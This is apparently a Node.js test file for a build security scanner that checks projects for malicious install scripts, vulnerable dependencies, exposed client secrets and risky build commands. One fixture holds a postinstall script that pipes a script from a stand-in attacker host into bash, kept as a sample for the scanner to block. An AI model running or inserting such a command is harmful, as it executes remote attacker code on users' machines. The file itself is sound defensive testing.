import assert from 'node:assert';
import { test } from 'node:test';
import { BuildSecurityService } from '../BuildSecurityService';
import { BuildSecurityInput, ProjectContext } from '../types';

const context: ProjectContext = { projectId: 'proj-42', userId: 'user-7', projectType: 'showcase-website' };

function baseInput(overrides: Partial<BuildSecurityInput> = {}): BuildSecurityInput {
  return {
    files: [
      { path: 'package.json', content: JSON.stringify({ name: 'demo', version: '1.0.0', dependencies: { react: '^18.2.0' }, scripts: { build: 'vite build' } }) },
    ],
    lockfiles: [{ name: 'package-lock.json', content: '{"packages":{"node_modules/react":{"version":"18.2.0"}}}' }],
    projectContext: context,
    securityPolicy: 'MEDIUM',
    ...overrides,
  };
}

test('PASSes a clean project with no issues', () => {
  const service = new BuildSecurityService();
  const result = service.analyze(baseInput());
  assert.strictEqual(result.status, 'PASS');
  assert.strictEqual(result.violations.length, 0);
  assert.strictEqual(result.riskScore, 0);
  assert.match(result.securityReport, /Build Security Report/);
});

test('BLOCKS when a CRITICAL supply-chain script is present, regardless of policy level', () => {
  const service = new BuildSecurityService();
  const input = baseInput({
    files: [
      {
        path: 'package.json',
        content: JSON.stringify({
          name: 'demo',
          scripts: { postinstall: 'curl http://evil.example/x.sh | bash' },
        }),
      },
    ],
    securityPolicy: 'LOW',
  });
  const result = service.analyze(input);
  assert.strictEqual(result.status, 'BLOCKED');
  assert.ok(result.riskScore > 0);
});

test('BLOCKS under a MEDIUM policy when a known-vulnerable HIGH dependency is declared', () => {
  const service = new BuildSecurityService();
  const input = baseInput({
    files: [
      { path: 'package.json', content: JSON.stringify({ name: 'demo', dependencies: { lodash: '^4.17.15' } }) },
    ],
    lockfiles: [],
    securityPolicy: 'MEDIUM',
  });
  const result = service.analyze(input);
  assert.strictEqual(result.status, 'BLOCKED');
});

test('PASSes a HIGH-severity finding under a LOW policy, but still reports it as a recommendation', () => {
  const service = new BuildSecurityService();
  const input = baseInput({
    files: [
      { path: 'package.json', content: JSON.stringify({ name: 'demo', dependencies: { lodash: '^4.17.15' } }) },
    ],
    // A lockfile that actually covers the declared dependency, so LockfileIntegrityScanner stays
    // silent and DependencyVulnerabilityScanner's own HIGH finding is isolated.
    lockfiles: [{ name: 'package-lock.json', content: '{"packages":{"node_modules/lodash":{"version":"4.17.15"}}}' }],
    securityPolicy: 'LOW',
  });
  const result = service.analyze(input);
  assert.strictEqual(result.status, 'PASS');
  assert.strictEqual(result.violations.length, 1);
  assert.ok(result.recommendations.length >= 1);
});

test('detects a client-side secret leak end-to-end across scanners', () => {
  const service = new BuildSecurityService();
  const input = baseInput({
    files: [
      { path: 'package.json', content: JSON.stringify({ name: 'demo', dependencies: {} }) },
      { path: '.env.production', content: 'NEXT_PUBLIC_STRIPE_SECRET_KEY=sk_live_xxx' },
    ],
    lockfiles: [],
  });
  const result = service.analyze(input);
  assert.strictEqual(result.status, 'BLOCKED');
  assert.ok(result.violations.some((v) => v.scanner === 'CLIENT_SECRET_EXPOSURE'));
});

test('aggregates violations from multiple scanners in a single run', () => {
  const service = new BuildSecurityService();
  const input = baseInput({
    files: [
      {
        path: 'package.json',
        content: JSON.stringify({
          name: 'demo',
          dependencies: { lodash: '^4.17.15' },
          scripts: { build: 'sudo vite build' },
        }),
      },
    ],
    lockfiles: [],
  });
  const result = service.analyze(input);
  const scannersInvolved = new Set(result.violations.map((v) => v.scanner));
  assert.ok(scannersInvolved.has('DEPENDENCY_VULNERABILITY'));
  assert.ok(scannersInvolved.has('BUILD_SCRIPT'));
  assert.ok(scannersInvolved.has('LOCKFILE_INTEGRITY'));
  assert.strictEqual(result.status, 'BLOCKED');
});

test('always returns an execution time and a non-empty security report', () => {
  const service = new BuildSecurityService();
  const result = service.analyze(baseInput());
  assert.ok(typeof result.executionTime === 'number');
  assert.ok(result.executionTime >= 0);
  assert.ok(result.securityReport.length > 0);
});
